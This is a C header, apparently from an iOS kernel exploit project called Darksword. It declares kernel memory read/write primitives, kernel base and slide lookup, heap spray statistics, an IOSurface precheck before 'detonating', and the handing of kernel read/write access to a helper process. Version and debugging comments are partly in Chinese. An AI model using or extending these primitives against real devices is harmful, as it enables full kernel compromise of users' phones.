//
//  Darksword.h
//  darksword
//

#ifndef ds_h
#define ds_h

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>

extern int control_socket;
extern int rw_socket;
extern uint64_t kernel_base;
extern uint64_t kernel_slide;

typedef void (*ds_log_callback_t)(const char *message);
typedef void (*ds_progress_callback_t)(double progress);
typedef void (*ds_stage_callback_t)(const char *stage);   // v198：细粒度打点（panic 后定位）

void ds_set_log_callback(ds_log_callback_t callback);
void ds_set_progress_callback(ds_progress_callback_t callback);
void ds_set_stage_callback(ds_stage_callback_t callback);        // v198
void ds_surface_stats(uint64_t *ok, uint64_t *fail);             // v198（能不能钉住页）
void ds_spray_stats(uint64_t *ok, uint64_t *fdFail, uint64_t *portFail,
                    uint64_t *infoFail, uint64_t *gencntZero);      // v199（喷 socket 到底成不成）
int ds_run(void);
bool ds_is_ready(void);
bool ds_iosurface_ok(void);   // v191: IOSurface 可用性预检（钉不住 wired 页就别起爆）
bool ds_isvalid(uint64_t addr);

uint64_t ds_kread64(uint64_t address);
uint32_t ds_kread32(uint64_t address);
uint16_t ds_kread16(uint64_t addr);
uint8_t ds_kread8(uint64_t addr);
void ds_kwrite64(uint64_t address, uint64_t value);
void ds_kwrite32(uint64_t address, uint32_t value);
void ds_kwrite16(uint64_t addr, uint16_t val);
void ds_kwrite8(uint64_t what, uint8_t val);
void ds_kread(uint64_t address, void *buffer, uint64_t size);
void ds_kwrite(uint64_t address, void *buffer, uint64_t size);
void ds_kwritezoneelement(uint64_t dst, const void *src, uint64_t len);
void ds_kreadbuf(uint64_t addr, void *buf, uint64_t len);
void ds_kwritebuf(uint64_t addr, const void *buf, uint64_t len);
void ds_khexdump(uint64_t addr, size_t size);
uint64_t ds_kreadptr(uint64_t va);
void ds_kread_set_tag(const char *tag);   // ★ 排障：标记"谁在读"
uint64_t ds_kread64_quiet(uint64_t where);   // 失败返回 0、不刷日志
uint32_t ds_kread32_quiet(uint64_t where);
uint64_t ds_kreadsmrptr(uint64_t va);
uint64_t ds_kallocarrdec(uint64_t ptr);

uint64_t ds_get_kernel_base(void);
uint64_t ds_get_kernel_slide(void);

uint64_t ds_get_pcbinfo(void);
uint64_t ds_get_rw_socket_pcb(void);

uint64_t ds_get_our_proc(void);
uint64_t ds_get_our_task(void);

// krw sharing with a spawned helper process
bool ds_adopt_krw(int ctrl_fd, int rwfd, uint64_t kbase, uint64_t kslide);
void ds_set_xproc_lock_path(const char *path);

#define SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(v) \
    ([[[UIDevice currentDevice] systemVersion] compare:v options:NSNumericSearch] != NSOrderedAscending)

#endif /* ds_h */
